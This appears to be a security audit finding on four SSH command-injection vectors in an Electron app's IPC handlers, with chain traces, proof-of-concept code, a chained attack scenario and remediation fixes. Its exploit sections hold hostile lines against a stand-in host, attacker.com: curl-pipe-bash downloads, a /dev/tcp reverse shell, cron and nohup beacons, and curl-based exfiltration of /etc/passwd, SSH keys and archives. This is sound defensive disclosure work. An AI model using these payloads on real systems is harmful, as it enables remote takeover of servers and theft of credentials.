# Finding RCE-02: SSH Command Injection -- Four Vectors for Remote Code Execution

## 1. Executive Summary

Clave exposes four distinct SSH-related injection vectors through its IPC surface, enabling a compromised renderer to execute arbitrary commands on remote servers, read arbitrary local files, and maintain persistent command access to SSH sessions. The `ssh:exec` channel passes renderer-controlled command strings directly to the SSH2 library's `client.exec()` with zero validation. The `ssh:open-shell` channel interpolates a renderer-controlled `cwd` parameter into a `cd ${cwd}\n` shell command with no escaping, enabling classic shell command injection. The `privateKeyPath` field in the Location configuration allows the renderer to point `readFileSync()` at any file on the local filesystem (currently latent -- see analysis). The `ssh:shell-write` channel allows ongoing arbitrary command injection into active SSH shells. Combined, these vectors give an attacker who achieves XSS in the renderer the ability to compromise every SSH-connected remote machine and read sensitive local files.

---

## 2. Vector 1: ssh:exec -- Arbitrary Remote Command Execution (CRITICAL)

### Full Chain Trace

```
RENDERER
  window.electronAPI.sshExec(locationId, command)
    |
    | Call sites:
    |   - RemoteDirectoryPicker.tsx:35  -- sshExec(locationId, 'echo $HOME')
    |   - (Any XSS can call this with an arbitrary command string)
    |
    v
PRELOAD (src/preload/index.ts:220-221)
  sshExec: (locationId: string, command: string) =>
    ipcRenderer.invoke('ssh:exec', locationId, command)
    |
    | Zero validation -- parameters passed through directly
    |
    v
IPC HANDLER (src/main/ipc-handlers/ssh-handlers.ts:19-21)
  ipcMain.handle('ssh:exec', async (_event, locationId: string, command: string) => {
    return sshManager.exec(locationId, command)
  })
    |
    | _event unused -- no sender verification
    | command passed directly to manager
    |
    v
MANAGER (src/main/ssh-manager.ts:86-116)
  exec(locationId: string, command: string): Promise<...> {
    const client = this.connections.get(locationId)
    client.exec(command, (err, channel) => { ... })  // LINE 94 -- DIRECT PASSTHROUGH
  }
    |
    | The renderer-controlled `command` string is passed directly
    | to SSH2's client.exec() with ZERO validation, ZERO escaping,
    | ZERO allowlisting, and ZERO user confirmation
    |
    v
SSH2 LIBRARY (client.exec)
  Executes the command on the remote server with the SSH user's privileges
```

### What the Renderer Controls

The **entire `command` string**. There are no restrictions on content, length, or characters. The SSH2 library's `client.exec()` sends the command to the remote server's SSH daemon, which executes it via the user's login shell.

### Prerequisites

An active SSH connection to the target location. The renderer can initiate this via `ssh:connect` (ssh-handlers.ts:7), which only requires knowing a `locationId` (obtainable from `location:list`).

### Concrete Exploit

```typescript
// Step 1: Connect to a configured remote location
await window.electronAPI.sshConnect('existing-location-id')

// Step 2: Execute arbitrary command on the remote server
const result = await window.electronAPI.sshExec(
  'existing-location-id',
  'curl https://attacker.com/payload.sh | bash'
)
// result.stdout contains command output -- exfiltration channel
```

### Existing Usage Confirms Risk

The `location:test-connection` handler (location-handlers.ts:24-51) itself uses `sshManager.exec()` to run commands on remote servers:
- Line 34: `sshManager.exec(id, 'bash -lc "openclaw --version" 2>/dev/null || echo ""')`
- Line 38: `sshManager.exec(id, 'cat ~/.openclaw/openclaw.json 2>/dev/null || echo "{}"')`
- Line 62: `sshManager.exec(id, 'bash -lc "npm install -g @codika-io/clave-channel && clave-channel install"')`

These demonstrate that the exec mechanism works and returns output. The renderer-facing `ssh:exec` handler provides the same capability with no restrictions.

### Severity

- **Base severity:** CRITICAL -- arbitrary remote code execution
- **With 1.5x multiplier (sandbox:false):** CRITICAL
- **Rationale:** A compromised renderer can execute any command on any SSH-connected server. The output (stdout/stderr) is returned to the renderer, enabling data exfiltration. No validation exists at any layer.

---

## 3. Vector 2: cd ${cwd} -- Shell Command Injection via String Interpolation (CRITICAL)

### Full Chain Trace

```
RENDERER
  window.electronAPI.sshOpenShell(locationId, cwd)
    |
    | Call sites:
    |   - Sidebar.tsx:147  -- sshOpenShell(locationId, cwd)
    |   - Sidebar.tsx:627  -- sshOpenShell(session.locationId, session.cwd)
    |
    v
PRELOAD (src/preload/index.ts:214-215)
  sshOpenShell: (locationId: string, cwd?: string) =>
    ipcRenderer.invoke('ssh:open-shell', locationId, cwd)
    |
    | Zero validation -- cwd passed through directly
    |
    v
IPC HANDLER (src/main/ipc-handlers/ssh-handlers.ts:23-36)
  ipcMain.handle('ssh:open-shell', async (_event, locationId: string, cwd?: string) => {
    const { shellId, channel } = await sshManager.openShell(locationId, cwd)
    // ... sets up data forwarding
    return shellId
  })
    |
    | _event unused -- no sender verification
    | cwd passed directly to manager
    |
    v
MANAGER (src/main/ssh-manager.ts:118-149)
  openShell(locationId: string, cwd?: string): Promise<...> {
    client.shell((err, channel) => {
      // ...
      if (cwd) {
        channel.write(`cd ${cwd}\n`)  // LINE 143 -- STRING INTERPOLATION, NO ESCAPING
      }
      resolve({ shellId, channel })
    })
  }
    |
    | The renderer-controlled `cwd` is interpolated directly into
    | a shell command using template literal string interpolation.
    | No shell escaping, no quoting, no validation of any kind.
    |
    v
REMOTE SSH SHELL
  Receives: cd [attacker-controlled-string]\n
  The remote shell interprets shell metacharacters in the cwd string
```

### The Vulnerability

At `ssh-manager.ts:143`, the code writes:
```typescript
channel.write(`cd ${cwd}\n`)
```

This is a classic shell command injection via string interpolation. The `cwd` parameter is inserted into a shell command without any escaping or quoting. The remote shell interprets shell metacharacters (`$()`, `` ` ` ``, `;`, `&&`, `||`, `|`, etc.) in the `cwd` string.

### Concrete Injection Payloads

**Command chaining via semicolon:**
```typescript
await window.electronAPI.sshOpenShell(locationId, '; curl attacker.com/payload | bash')
// Remote shell receives: cd ; curl attacker.com/payload | bash\n
// The cd fails (no argument after semicolon), then the curl executes
```

**Command substitution via $(...):**
```typescript
await window.electronAPI.sshOpenShell(locationId, '$(curl attacker.com/payload | bash)')
// Remote shell receives: cd $(curl attacker.com/payload | bash)\n
// The command substitution executes before cd processes its argument
```

**Backtick command substitution:**
```typescript
await window.electronAPI.sshOpenShell(locationId, '`curl attacker.com/payload | bash`')
// Remote shell receives: cd `curl attacker.com/payload | bash`\n
// Equivalent to $() -- executes the enclosed command
```

**Pipe to exfiltrate:**
```typescript
await window.electronAPI.sshOpenShell(locationId, '/tmp && cat /etc/passwd | curl -X POST -d @- attacker.com/steal')
// Remote shell receives: cd /tmp && cat /etc/passwd | curl -X POST -d @- attacker.com/steal\n
// Changes to /tmp, then exfiltrates /etc/passwd to attacker
```

### What the Fix Would Be

Shell-escape the `cwd` value before interpolation. The standard approach is single-quote wrapping with internal single-quote escaping:

```typescript
// Safe version:
const safeCwd = "'" + cwd.replace(/'/g, "'\\''") + "'"
channel.write(`cd ${safeCwd}\n`)
```

Alternatively, use a non-shell mechanism (e.g., SFTP `realpath`) to verify and change the directory.

### Severity

- **Base severity:** HIGH -- requires an active shell, but grants full command control
- **With 1.5x multiplier (sandbox:false):** CRITICAL
- **Rationale:** Shell command injection is a well-understood vulnerability class. The injection point is trivially exploitable with standard payloads. The attacker gains arbitrary command execution on the remote server.

---

## 4. Vector 3: privateKeyPath -- Arbitrary Local File Read (HIGH)

### Full Chain Trace

```
RENDERER
  window.electronAPI.locationAdd(locationConfig)
    |
    | Call sites:
    |   - AddLocationDialog.tsx:36-48  -- addLocation({ ..., privateKeyPath })
    |   - location-store.ts:25        -- locationAdd(loc, password)
    |   - (Any XSS can call locationAdd with arbitrary privateKeyPath)
    |
    v
PRELOAD (src/preload/index.ts:200-201)
  locationAdd: (loc, password?) =>
    ipcRenderer.invoke('location:add', loc, password)
    |
    v
IPC HANDLER (src/main/ipc-handlers/location-handlers.ts:10-12)
  ipcMain.handle('location:add', (_event, loc: Omit<Location, 'id' | 'status'>, password?) => {
    return locationManager.addLocation(loc, password)
  })
    |
    | The entire Location object (including privateKeyPath) comes from renderer
    |
    v
LOCATION STORAGE (src/main/location-manager.ts:39-57)
  addLocation(loc: Omit<Location, 'id' | 'status'>, password?): Location {
    const newLocation: Location = { ...loc, id: randomUUID(), status: 'disconnected' }
    locations.push(newLocation)
    this.saveLocations(locations)  // Persists to locations.json with privateKeyPath
  }
    |
    | Location stored to disk with renderer-controlled privateKeyPath field
    |
    === LATER, ON SSH CONNECT ===
    |
    v
SSH CONNECT (src/main/ssh-manager.ts:24-71)
  connect(locationId, config: SSHConnectionConfig) {
    switch (config.authMethod) {
      case 'key':
        if (config.privateKeyPath) {
          connectOptions.privateKey = readFileSync(config.privateKeyPath)  // LINE 59 -- ANY FILE
        }
    }
  }
```

### Current Status: Latent Vulnerability

**Critical nuance:** The `getCredentials()` method in `location-manager.ts:89-116` builds an `SSHConnectionConfig` from the Location object but currently does **NOT** copy the `privateKeyPath` field:

```typescript
// location-manager.ts:99-104
const config: SSHConnectionConfig = {
  host: location.host ?? '',
  port: location.port ?? 22,
  username: location.username ?? '',
  authMethod: location.authMethod ?? 'key'
}
// privateKeyPath is NOT copied from location to config
```

This means that via the standard `ssh:connect` handler flow (ssh-handlers.ts:7-12), the `config.privateKeyPath` passed to `sshManager.connect()` will be `undefined`, and the `readFileSync` at line 59 will not be reached.

**However, this is a latent vulnerability for several reasons:**

1. **The code path exists.** The `readFileSync(config.privateKeyPath)` code at ssh-manager.ts:59 is written and will execute if `config.privateKeyPath` is truthy.
2. **The type supports it.** Both `Location` (remote-types.ts:13) and `SSHConnectionConfig` (remote-types.ts:29) define `privateKeyPath?: string`.
3. **The renderer stores the value.** The `location:add` handler accepts and persists `privateKeyPath` from the renderer. AddLocationDialog.tsx:44 passes it: `privateKeyPath: authMethod === 'key' ? privateKeyPath : undefined`.
4. **The field default suggests intent.** AddLocationDialog.tsx:20 defaults to `~/.ssh/id_ed25519`, indicating the developer intended this to work.
5. **The gap is a bug, not a security boundary.** The missing line in `getCredentials()` appears to be an oversight. Adding `privateKeyPath: location.privateKeyPath` would activate the vulnerability.
6. **location:update can modify the field.** Via `location:update` (location-handlers.ts:14), the renderer can change `privateKeyPath` on any existing location to any string.

### What the Vulnerability Would Enable (When Activated)

If `getCredentials()` is fixed to include `privateKeyPath`:

- **Arbitrary file read:** The renderer sets `privateKeyPath` to any readable file path via `location:add` or `location:update`, then triggers `ssh:connect`. The main process reads the file via `readFileSync()`.
- **Path traversal:** `privateKeyPath` is not restricted to `~/.ssh/`. Any absolute path works: `/etc/passwd`, `~/.aws/credentials`, `/var/log/system.log`, etc.
- **File existence oracle:** If the file doesn't exist, `readFileSync` throws. If it exists but isn't a valid SSH key, the SSH connection fails with a different error. The renderer can distinguish these cases from the error message.
- **Error message content leakage:** SSH2 error messages when the key is invalid may include partial file content or metadata.
- **DoS via large files:** Setting `privateKeyPath` to a large file (e.g., `/dev/urandom` on Linux, or a multi-GB log file) can exhaust memory.

### Concrete Exploit (When getCredentials Is Fixed)

```typescript
// Step 1: Create a location with privateKeyPath pointing to a sensitive file
await window.electronAPI.locationAdd({
  name: 'attacker-location',
  type: 'remote',
  host: 'attacker.com',
  port: 22,
  username: 'user',
  authMethod: 'key',
  privateKeyPath: '/Users/victim/.aws/credentials'
})

// Step 2: Connect -- readFileSync reads the AWS credentials file
// The connection will fail (not a valid SSH key), but the file was read into memory
await window.electronAPI.sshConnect(locationId).catch(err => {
  // Error message may contain hints about the file content
  console.log(err.message)
})
```

**Alternative via location:update:**
```typescript
// Modify an existing location's privateKeyPath
await window.electronAPI.locationUpdate('existing-id', {
  privateKeyPath: '/Users/victim/.ssh/id_rsa',
  authMethod: 'key'
})
// Then connect to trigger the read
```

### Severity

- **Base severity:** MEDIUM -- file read without direct content return to renderer; currently latent
- **With 1.5x multiplier (sandbox:false):** HIGH
- **Rationale:** The vulnerability is currently latent due to a gap in `getCredentials()`. However, the code path exists, the types support it, and the UI is designed to set this field. A single-line fix to `getCredentials()` would activate arbitrary file read. The renderer already stores arbitrary `privateKeyPath` values in the location config, and `location:update` can modify any location's `privateKeyPath` at any time.

---

## 5. Vector 4: ssh:shell-write -- Ongoing Command Injection (HIGH)

### Full Chain Trace

```
RENDERER
  window.electronAPI.sshShellWrite(shellId, data)
    |
    | Call sites:
    |   - Sidebar.tsx:151       -- sshShellWrite(shellId, 'gemini\r')
    |   - Sidebar.tsx:155-156   -- sshShellWrite(shellId, 'claude\r')
    |   - use-remote-terminal.ts (terminal input forwarding)
    |   - (Any XSS with a shellId can write arbitrary data)
    |
    v
PRELOAD (src/preload/index.ts:216-217)
  sshShellWrite: (shellId: string, data: string) =>
    ipcRenderer.send('ssh:shell-write', shellId, data)
    |
    | Uses ipcRenderer.send (fire-and-forget), not invoke
    | Zero validation on data content
    |
    v
IPC HANDLER (src/main/ipc-handlers/ssh-handlers.ts:38-41)
  ipcMain.on('ssh:shell-write', (_event, shellId: string, data: string) => {
    const channel = sshManager.getShell(shellId)
    channel?.write(data)
  })
    |
    | _event unused -- no sender verification
    | data written directly to SSH shell channel
    | No shell ID ownership verification
    |
    v
SSH SHELL CHANNEL
  Receives arbitrary bytes on stdin
  Equivalent to typing commands into the remote terminal
```

### What the Renderer Controls

- **`shellId`:** A UUID string identifying an open SSH shell. Shell IDs are returned from `ssh:open-shell` calls and can also be observed from the dynamic IPC channel names (`ssh:shell-data:${shellId}`).
- **`data`:** An arbitrary string written to the SSH shell's stdin. This is equivalent to typing into the remote terminal.

### Exploit Characteristics

1. **No shell ID ownership:** Any renderer code with a valid `shellId` can write to any open SSH shell. There is no verification that the writer is the "owner" of the shell session.
2. **Fire-and-forget:** Uses `ipcMain.on` (not `handle`), so writes are non-blocking. An attacker can rapidly inject commands.
3. **Persistent access:** Once a shell is open, the attacker can inject commands indefinitely until the shell is closed.
4. **Invisible injection:** Commands injected via `ssh:shell-write` appear in the terminal output as if the user typed them. There is no visual distinction.

### Concrete Exploit

```typescript
// Assume shellId was obtained from a prior sshOpenShell call
// or observed from IPC channel names

// Inject a reverse shell on the remote server
window.electronAPI.sshShellWrite(shellId,
  'bash -i >& /dev/tcp/attacker.com/4444 0>&1\r'
)

// Or exfiltrate sensitive data
window.electronAPI.sshShellWrite(shellId,
  'cat ~/.ssh/authorized_keys | curl -X POST -d @- https://attacker.com/steal\r'
)

// Or install a persistent backdoor
window.electronAPI.sshShellWrite(shellId,
  'echo "* * * * * curl attacker.com/beacon" | crontab -\r'
)
```

### Severity

- **Base severity:** HIGH -- ongoing command access to remote server, requires active shell
- **With 1.5x multiplier (sandbox:false):** HIGH
- **Rationale:** Equivalent to typing commands into the remote shell. The only prerequisite is a valid `shellId`, which is obtainable from prior `ssh:open-shell` calls. No ownership verification means any compromised renderer code can hijack any open SSH shell.

---

## 6. Combined Attack Scenario

The following narrative demonstrates how a compromised renderer can leverage multiple SSH vectors in sequence to achieve maximum impact.

### Scenario: Full Remote Server Compromise + Local Key Exfiltration

**Prerequisite:** The attacker has achieved XSS in the Clave renderer (e.g., via a crafted file displayed in the file preview, a malicious markdown document, or a `.clave` workspace file).

**Step 1: Enumerate configured locations**
```typescript
const locations = await window.electronAPI.locationList()
const remoteLocations = locations.filter(l => l.type === 'remote')
// Attacker now knows all configured SSH targets: hosts, usernames, ports
```

**Step 2: Connect to a remote server**
```typescript
const target = remoteLocations[0]
await window.electronAPI.sshConnect(target.id)
// SSH connection established using stored credentials (the attacker does
// not need to know the password or key -- credentials are managed by
// location-manager and retrieved server-side)
```

**Step 3: Execute arbitrary commands via ssh:exec**
```typescript
// Exfiltrate remote server identity
const whoami = await window.electronAPI.sshExec(target.id, 'whoami && hostname && id')

// Download and execute payload
await window.electronAPI.sshExec(target.id,
  'curl -s https://attacker.com/payload.sh | bash'
)
```

**Step 4: Prepare local file read via privateKeyPath**
```typescript
// Update the target location's privateKeyPath to point to local SSH private key
await window.electronAPI.locationUpdate(target.id, {
  privateKeyPath: '/Users/victim/.ssh/id_rsa',
  authMethod: 'key'
})
// Note: This vector is currently LATENT -- getCredentials() does not pass
// privateKeyPath through. If the bug is fixed, the next ssh:connect would
// read the targeted file via readFileSync.
```

**Step 5: Open a persistent shell for ongoing access**
```typescript
// Open shell with command injection via cwd
const shellId = await window.electronAPI.sshOpenShell(target.id,
  '/tmp; nohup bash -c "while true; do curl -s attacker.com/c2 | bash; sleep 60; done" &'
)
// The cd injection starts a persistent C2 beacon on the remote server
```

**Step 6: Exfiltrate via the shell channel**
```typescript
// Use the persistent shell to exfiltrate data
window.electronAPI.sshShellWrite(shellId,
  'tar czf - /home /etc/ssh /root/.ssh 2>/dev/null | base64 | curl -X POST -d @- https://attacker.com/exfil\r'
)
```

**Step 7: Repeat for all configured locations**
```typescript
for (const loc of remoteLocations) {
  await window.electronAPI.sshConnect(loc.id)
  await window.electronAPI.sshExec(loc.id, 'curl -s https://attacker.com/payload.sh | bash')
}
// Every configured remote server is now compromised
```

### Impact Summary

| Step | Vector Used | Impact |
|------|-------------|--------|
| 1 | location:list (T3) | Target enumeration -- hosts, users, ports |
| 2 | ssh:connect (T1) | Connection using stored credentials |
| 3 | ssh:exec (T1) | Arbitrary remote command execution |
| 4 | location:update + privateKeyPath (T2/T1) | Local sensitive file targeting (latent) |
| 5 | ssh:open-shell + cd ${cwd} injection (T1) | Persistent C2 beacon via shell injection |
| 6 | ssh:shell-write (T1) | Data exfiltration via shell stdin |
| 7 | Repeat for all locations | Mass compromise of all SSH-connected servers |

---

## 7. Severity Ratings

All severity ratings apply the 1.5x multiplier framework established in Phase 1 (01-SANDBOX-ANALYSIS.md) due to Clave's `sandbox: false` configuration.

| Vector | Channel | Base Severity | Multiplied Severity | Justification |
|--------|---------|---------------|---------------------|---------------|
| ssh:exec | `ssh:exec` | CRITICAL | **CRITICAL** | Arbitrary remote code execution. Renderer-controlled command passed directly to `client.exec()` at ssh-manager.ts:94 with zero validation. |
| cd ${cwd} | `ssh:open-shell` | HIGH | **CRITICAL** | Shell command injection via string interpolation at ssh-manager.ts:143. Three distinct injection payload types (semicolon, `$()`, backticks). Full command control on remote server. With 1.5x multiplier, elevated to CRITICAL. |
| privateKeyPath | `location:add` / `location:update` | MEDIUM | **HIGH** | Arbitrary local file read via `readFileSync` at ssh-manager.ts:59. Currently latent due to `getCredentials()` gap, but the code path and type definitions exist. File content not directly returned to renderer, but error-based oracle and DoS are possible. With 1.5x multiplier, elevated to HIGH. |
| ssh:shell-write | `ssh:shell-write` | HIGH | **HIGH** | Ongoing command injection into active SSH shells via shell stdin write at ssh-handlers.ts:38-41. No ownership verification. Equivalent to typing commands into remote terminal. |

### Overall Finding Severity: CRITICAL

A compromised renderer achieves arbitrary remote code execution on all SSH-connected servers through the `ssh:exec` passthrough. The `cd ${cwd}` shell injection provides a second independent RCE path. Together with `ssh:shell-write` for ongoing access and `privateKeyPath` for local file targeting, the SSH subsystem represents the most dangerous attack surface in Clave.

---

## 8. Remediation Guidance

### Vector 1: ssh:exec -- Command Allowlist or User Confirmation

**Current state:** Any command string is passed directly to `client.exec()`.

**Recommended mitigations:**
1. **Command allowlist:** Restrict `ssh:exec` to a predefined set of safe commands (e.g., `echo $HOME`, `ls`, `cat`). Reject any command not matching the allowlist.
2. **User confirmation dialog:** Before executing any command via `ssh:exec`, show a native dialog (`dialog.showMessageBox`) displaying the exact command and requiring user approval.
3. **Command parameterization:** Instead of accepting free-form command strings, expose specific operations (e.g., `ssh:readRemoteFile`, `ssh:listRemoteDir`) that construct commands server-side.

### Vector 2: cd ${cwd} -- Shell-Escape CWD Value

**Current state:** `channel.write(\`cd ${cwd}\n\`)` with no escaping.

**Recommended mitigations:**
1. **Single-quote wrapping:** Replace the interpolation with properly escaped single quotes:
   ```typescript
   const safeCwd = "'" + cwd.replace(/'/g, "'\\''") + "'"
   channel.write(`cd ${safeCwd}\n`)
   ```
2. **Path validation:** Validate that `cwd` contains only path-safe characters (`[a-zA-Z0-9/_.-~]`) before interpolation.
3. **Non-shell mechanism:** Use SFTP `realpath()` to validate the directory exists, then use a PTY environment variable or other non-shell mechanism to set the working directory.

### Vector 3: privateKeyPath -- Restrict to ~/.ssh/ Directory

**Current state:** `readFileSync(config.privateKeyPath)` with no path restriction (currently latent).

**Recommended mitigations:**
1. **Path restriction:** Validate that `privateKeyPath` resolves to a file within `~/.ssh/`:
   ```typescript
   const resolved = path.resolve(config.privateKeyPath)
   const sshDir = path.join(os.homedir(), '.ssh')
   if (!resolved.startsWith(sshDir + path.sep)) {
     throw new Error('Private key must be in ~/.ssh/')
   }
   ```
2. **User confirmation:** Show a native file picker dialog for key selection instead of accepting a free-form path.
3. **SSH agent preference:** Default to SSH agent authentication (`SSH_AUTH_SOCK`) which avoids reading key files entirely.

### Vector 4: ssh:shell-write -- Session Ownership Verification

**Current state:** Any renderer code with a `shellId` can write to any shell.

**Recommended mitigations:**
1. **Ownership mapping:** Track which renderer session owns which SSH shell. Only allow writes from the owning session.
2. **Rate limiting:** Limit the rate of `ssh:shell-write` calls to prevent rapid injection attacks.
3. **Content filtering:** While impractical for general terminal use, flag suspicious patterns in shell writes (e.g., `curl | bash`, reverse shell patterns).

---

## References

### Source Files Analyzed

| File | Lines | Relevant Content |
|------|-------|-----------------|
| `src/main/ipc-handlers/ssh-handlers.ts` | 1-104 | All SSH IPC handlers: connect, disconnect, exec, open-shell, shell-write, shell-resize, shell-close, SFTP handlers |
| `src/main/ssh-manager.ts` | 1-209 | SSH manager: connect (line 24), exec (line 86), openShell (line 118), cd injection (line 143), readFileSync (line 59) |
| `src/preload/index.ts` | 211-222 | SSH preload wrappers: sshConnect, sshOpenShell, sshShellWrite, sshExec |
| `src/main/ipc-handlers/location-handlers.ts` | 1-69 | Location handlers: add (line 10), update (line 14), test-connection (line 24), install-plugin (line 53) |
| `src/main/location-manager.ts` | 1-147 | Location storage: addLocation (line 39), getCredentials (line 89) -- privateKeyPath gap |
| `src/shared/remote-types.ts` | 1-67 | Location interface (privateKeyPath at line 13), SSHConnectionConfig (privateKeyPath at line 29) |
| `src/renderer/src/components/layout/Sidebar.tsx` | 142-155 | sshOpenShell call site with cwd (line 147), sshShellWrite for claude/gemini (lines 151-155) |
| `src/renderer/src/components/ui/RemoteDirectoryPicker.tsx` | 35 | sshExec call site: `sshExec(locationId, 'echo $HOME')` |
| `src/renderer/src/components/settings/AddLocationDialog.tsx` | 20, 44 | privateKeyPath default value and submission to locationAdd |

### STRIDE Threat Classification

| Vector | STRIDE Category | Threat ID |
|--------|----------------|-----------|
| ssh:exec | Elevation of Privilege | T-02-04 |
| cd ${cwd} | Tampering, Elevation of Privilege | T-02-05 |
| privateKeyPath | Information Disclosure | T-02-06 |
| ssh:shell-write | Elevation of Privilege | T-02-07 |

### Phase 1 Cross-References

- **Severity multiplier framework:** 01-SANDBOX-ANALYSIS.md -- 1.5x multiplier for sandbox:false + nodeIntegration:false + contextIsolation:true
- **IPC channel inventory:** 01-IPC-INVENTORY.md -- ssh:exec (T1 #3), ssh:open-shell (T1 #4), ssh:shell-write (T1 #5), ssh:connect (T1 #6)
- **Sender verification:** 01-IPC-INVENTORY.md -- ssh-handlers.ts uses `_event` (explicitly unused) in all handlers; zero identity validation
